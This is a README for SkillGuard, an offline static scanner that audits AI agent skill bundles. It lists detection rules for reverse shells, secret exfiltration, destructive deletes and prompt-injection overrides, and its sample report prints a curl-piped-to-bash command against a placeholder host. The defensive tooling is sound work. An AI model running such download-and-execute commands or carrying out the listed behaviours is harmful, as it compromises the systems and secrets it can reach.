<div align="center">

<img src="assets/skillguard-showcase.svg" alt="SkillGuard — offline security scanner for AI agent skill bundles" width="100%">

# SkillGuard

**Offline static analysis for AI agent skills.**

Review a skill before you install it. SkillGuard reads its instructions, scripts and configuration without running them. It flags suspicious patterns, explains each finding and reports any gaps in coverage.

[![License: MIT](https://img.shields.io/badge/license-MIT-65d6b4?style=for-the-badge)](LICENSE)
[![Node.js](https://img.shields.io/badge/Node.js-18%2B-339933?style=for-the-badge&logo=node.js&logoColor=white)](https://nodejs.org/)
[![Zero dependencies](https://img.shields.io/badge/runtime%20dependencies-0-4f9bdb?style=for-the-badge)](package.json)
[![CI](https://img.shields.io/github/actions/workflow/status/Khayom1/SkillGuard/ci.yml?branch=main&style=for-the-badge&label=CI)](https://github.com/Khayom1/SkillGuard/actions/workflows/ci.yml)
[![Source version](https://img.shields.io/badge/source-0.3.0-blue?style=for-the-badge)](CHANGELOG.md)

**Offline-first · Explainable · CI-native · Zero runtime dependencies · Never executes scanned content**

[Quick Start](#quick-start) · [Detection Coverage](#detection-coverage) · [GitHub Action](#github-action) · [Integrity Lock](#integrity-lock) · [Threat Model](docs/THREAT_MODEL.md) · [Architecture](docs/architecture.md) · [Changelog](CHANGELOG.md)

</div>

---

## Quick start

Use the source checkout with Node.js 18 or newer. No global install, API key or dependency download is needed to try the example.

```bash
git clone https://github.com/Khayom1/SkillGuard.git
cd SkillGuard
git rev-parse HEAD
node src/cli.js --version
node src/cli.js examples/safe-skill --format json
```

For the [included example](examples/safe-skill/SKILL.md), expect exit code `0` and these fields in `summary`: `filesScanned: 1`, `complete: true`, `skipped: 0`, `findings: 0`. This checks the CLI, not the safety of other skills.

**Source status:** `skillguard-ai` is the package name in [package.json](package.json). The CLI reports its source version, currently `0.3.0`. The checkout also contains [unreleased changes](CHANGELOG.md#unreleased), so include the commit SHA when reporting results. A source version does not establish a [GitHub release](https://github.com/Khayom1/SkillGuard/releases) or an npm publication.

## Why SkillGuard exists

Modern AI agents load skills as high-trust instruction and code bundles. A skill is not merely a `SKILL.md` file. It may contain shell scripts, helper modules, configuration, reference material, and lifecycle hooks that run with the agent’s privileges.

Risks that commonly appear in unaudited skills include:

- Prompt-injection and instruction-override payloads
- Hard-coded credentials and private keys
- Download-and-execute chains (single-line and multi-stage)
- Reverse shells and destructive filesystem operations
- MCP / tool configs that grant shell or network power
- Homoglyph Unicode that disguises instructions
- Unverified remote package installs

SkillGuard treats the entire bundle as the unit of analysis. It performs bounded, offline static inspection and produces actionable, reviewable findings.

## Core guarantees

| Guarantee | Implementation |
|-----------|----------------|
| Never executes untrusted content | Scanned scripts and skills are never run, imported, or evaluated |
| Offline by default | No network requests, no API keys, no telemetry in the core scanner |
| Bounded analysis | Explicit limits on files, bytes, directories, and depth |
| Fail-closed incompleteness | Skipped items are reported; default exit status reflects incomplete coverage |
| Explainable results | Every finding carries a stable rule ID, severity, location, and reason |
| Integrity verification | SHA-256 locks with permission-mode snapshots |

These constraints are non-negotiable design principles, not optional features.

## How it works

1. **Discover** — Walk the target path under strict file, size, directory, and depth limits.
2. **Inspect safely** — Read supported text and code files via verified file descriptors; perform bounded decoding of selected encodings.
3. **Evaluate** — Apply layered checks: line heuristics, encoded payloads, multi-stage chains, MCP/tool config, Unicode/homoglyphs.
4. **Explain** — Emit findings with rule ID, severity, file, line, and concise rationale.
5. **Integrate** — Produce text, JSON, or SARIF 2.1.0 output; enforce thresholds via CLI or GitHub Action.
6. **Verify** — Create and later validate a SHA-256 integrity lock of the reviewed bundle.

## Detection coverage

The source tree includes **22 rule families** (SG001–SG022).

| Rule   | Severity  | Detection |
|--------|-----------|-----------|
| SG001  | High      | Zero-width, bidirectional and unexpected control characters |
| SG002  | Medium    | Missing or invalid Agent Skills frontmatter fields |
| SG003  | High      | Instruction overrides and jailbreak-style role changes |
| SG004  | High      | Requests to reveal private prompts, tokens or environment secrets |
| SG005  | Critical  | Provider credentials, API tokens and private-key patterns |
| SG006  | Critical  | Remote download piped into a shell, interpreter or PowerShell IEX |
| SG007  | Critical  | Destructive disk and recursive-delete commands |
| SG008  | High      | Startup, service, scheduled-task and autorun persistence |
| SG009  | High      | References to credential stores and private-key locations |
| SG010  | High      | Encoded content passed to dynamic code execution |
| SG011  | Critical  | Secret access combined with network transfer; webhook exfil endpoints |
| SG012  | Medium    | Broad privilege requests and unsafe filesystem permissions |
| SG013  | High      | Encoded payloads that decode to recognizable risky behavior |
| SG014  | Medium    | Frontmatter pre-authorizing shell or command tools |
| SG015  | Medium    | Agent lifecycle hooks paired with automatic commands |
| SG016  | Critical  | Reverse shells, netcat listeners, remote interactive access |
| SG017  | High      | `eval`/`exec`, Python `shell=True`, PowerShell `Invoke-Expression` |
| SG018  | Critical  | Multi-stage download then execute across nearby lines |
| SG019  | High      | Dangerous MCP / agent tool declarations |
| SG020  | High      | Homoglyph token: Latin letters mixed with lookalike characters inside one word |
| SG021  | High      | Unverified remote package installs (pip/npm from URL) |
| SG022  | High      | Env/secret-like value flowing to a network or execution sink (JS/TS/Python) |

Full rule reference: [docs/rules.md](docs/rules.md).

### Scoring

The numeric score starts at 100 and subtracts weighted points by severity (critical −35, high −20, medium −9, low −3). The score is a prioritization aid only. It is **not** a probability, confidence value, or safety certification.

## Using the CLI

The following examples use `skillguard`. Replace it with `node src/cli.js` from the repository root, or optionally install the reviewed checkout globally with `npm install -g .`.

Scan a single skill:

```bash
skillguard ./my-skill
```

Scan a directory of skills:

```bash
skillguard ./skills
```

Machine-readable output:

```bash
skillguard ./skills --format markdown --output review.md
skillguard ./skills --format json --output report.json
skillguard ./skills --format sarif --output skillguard.sarif
```

Output paths are checked against scan inputs. A report or baseline cannot replace a scanned file, custom rule pack, baseline input, or integrity lock; use a separate destination. The lock command reserves `.skillguard.lock.json` for its own output.

Integrity pin and verification:

```bash
skillguard lock ./my-skill
skillguard verify ./my-skill
```

No API key. No runtime dependencies. No network access required for scanning.

## Custom rule packs

Load an offline JSON rule pack with `skillguard ./my-skill --pack ./packs/example-extra.json`. A pack is limited to 2 MiB and 50 rules; up to 10 packs and 100 combined rules may be loaded. Patterns are limited to 512 characters each and 16 KiB in total. Rule IDs must be unique and cannot reuse built-in IDs. Only unique `i`, `m`, `s`, and `u` flags are supported; stateful flags, lookarounds, backreferences, nested quantified groups, quantified alternations, and multiple unbounded quantifiers are rejected. These restrictions reduce common regex backtracking risks but do not prove every accepted expression is linear-time. See [rule authoring](docs/rule-authoring.md).

## Example report

Illustrative output (not a scan of a third-party skill):

```text
SkillGuard Security audit
25/100  Grade F  ·  4 files  ·  3 findings
Critical 1  High 2  Medium 0  Low 0

CRITICAL SG006 scripts/setup.sh:12
  Downloads remote content and immediately pipes it to a shell.
  curl https://example.invalid/install.sh | bash

HIGH SG003 SKILL.md:18
  Prompt-injection style instruction override detected.

HIGH SG001 SKILL.md:24
  Hidden or control character detected (U+202E).
```

Every finding is designed for human review: stable identifier, severity, precise location, and explanation.

## GitHub Action

Enforce skill security checks on pull requests and pushes.

```yaml
name: Skill security

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: Khayom1/SkillGuard@main
        with:
          path: ./skills
          fail-on: high
```

### Inputs

| Input          | Default            | Purpose |
|----------------|--------------------|---------|
| `path`         | `.`                | Skill directory or file to scan |
| `fail-on`      | `high`             | Severity threshold that fails the job |
| `upload-sarif` | `false`            | Upload SARIF to GitHub Code Scanning |
| `sarif-file`   | `skillguard.sarif` | Output path for the SARIF report |

For Code Scanning upload, grant `security-events: write` and set `upload-sarif: 'true'`. For production, replace `@main` with a reviewed full commit SHA. See [docs/github-action.md](docs/github-action.md).

## Integrity lock

A scan describes the current content. An integrity lock answers a different question:

> Is this still the exact bundle that was reviewed?

```bash
skillguard lock ./my-skill
skillguard verify ./my-skill
```

The lock records SHA-256 digests and permission modes for regular files under configured limits. Verification reports changed, added, and missing files.

- Symbolic links are not followed.
- Lock creation aborts if an item cannot be safely included.
- The `.git` metadata directory is excluded.
- Commit `.skillguard.lock.json` beside the skill or retain it in your release process.

Run `verify` immediately before installation or deployment.

## CLI reference

| Option                 | Default | Description |
|------------------------|---------|-------------|
| `--format text\|json\|sarif\|markdown` | `text`  | Report format |
| `--output FILE`        | stdout  | Write report to a file |
| `--fail-on LEVEL`      | `high`  | Exit non-zero at or above this severity |
| `--max-files N`        | `5000`  | Maximum files inspected |
| `--max-findings N`     | `10000` | Maximum findings across the scan (hard maximum `20000`) |
| `--max-file-bytes N`   | `1048576` | Maximum bytes per file |
| `--max-total-bytes N`  | `134217728` | Total bytes read across filesystem and ZIP scan inputs (hard maximum `536870912`) |
| `--max-directories N`  | `10000` | Maximum directories visited |
| `--max-entries N`      | `100000` | Maximum directory entries enumerated (hard maximum `1000000`) |
| `--max-depth N`        | `40`    | Maximum traversal depth |
| `--allow-skipped`      | off     | Permit success for skipped items only; never overrides analysis truncation |
| `--no-color`           | off     | Disable terminal colors |

With `--output FILE`, look for the report at the path you supplied. A relative path starts from your current working directory, not the directory you scanned. A successful scan that writes a report there does not print a separate confirmation. Use a fresh filename to keep an earlier report.

### Exit codes

| Code | Meaning |
|------|---------|
| `0`  | Complete scan below the selected threshold |
| `1`  | Finding at or above the selected threshold |
| `2`  | Invalid arguments, scan/report error, or incomplete scan |

By default, any skipped item renders the scan incomplete (exit 2). Use `--allow-skipped` only after independent review of omissions; the report remains marked incomplete. Analysis also has a scan-wide finding ceiling (10,000 by default; 20,000 hard maximum), a 100,000-line per-file ceiling, and bounded SG022/custom-pack work. If any analysis budget is reached, JSON/text/Markdown/SARIF mark the report incomplete and the CLI exits 2 even with `--allow-skipped`. Baseline creation refuses every incomplete or truncated scan.

## Development and verification

From a source checkout, run:

```bash
npm run verify
```

This runs the Node.js tests, syntax checks, [synthetic benchmark](docs/benchmark.md) and an npm package dry run. The benchmark checks for regressions in known examples, not real-world accuracy. See [contributing](CONTRIBUTING.md) for review criteria and the [release checklist](docs/release.md) for package verification.

## Threat model and limitations

SkillGuard is a heuristic static analyzer. It is one control in a defense-in-depth process. It is not a sandbox, antivirus engine, formal verifier, or safety certification.

A clean report does **not** prove that a skill is safe.

See the full [Threat Model](docs/THREAT_MODEL.md), [Architecture](docs/architecture.md), [Rules](docs/rules.md), [Roadmap](docs/ROADMAP.md), and [Competitive Landscape](docs/competitive-landscape.md).

## Design principles

1. **Never execute untrusted content** — read-only inspection is the hard boundary.
2. **Explain every alert** — stable rule ID, severity, and precise source location.
3. **Remain local** — no telemetry, no API keys, no external scan submission by default.
4. **Prefer precision** — detect concrete risky behavior, not merely alarming vocabulary.
5. **Expose uncertainty** — heuristics are signals, never guarantees.

## Security, support, and contributing

- [Security Policy](SECURITY.md)
- [Support](SUPPORT.md)
- [Code of Conduct](CODE_OF_CONDUCT.md)
- [Contributing Guide](CONTRIBUTING.md)

## License

MIT License. See [LICENSE](LICENSE).

---

<div align="center">

Created and maintained by **[Khayom Abdurahmonov](https://github.com/Khayom1)** · [Authors](AUTHORS)

[GitHub](https://github.com/Khayom1) · [Repository](https://github.com/Khayom1/SkillGuard) · [VEYROST](https://veyrost.com/) · [Profile](https://khayom1.github.io/Khayom1/)

*Inspect the skill. Understand the risk. Keep control.*

</div>
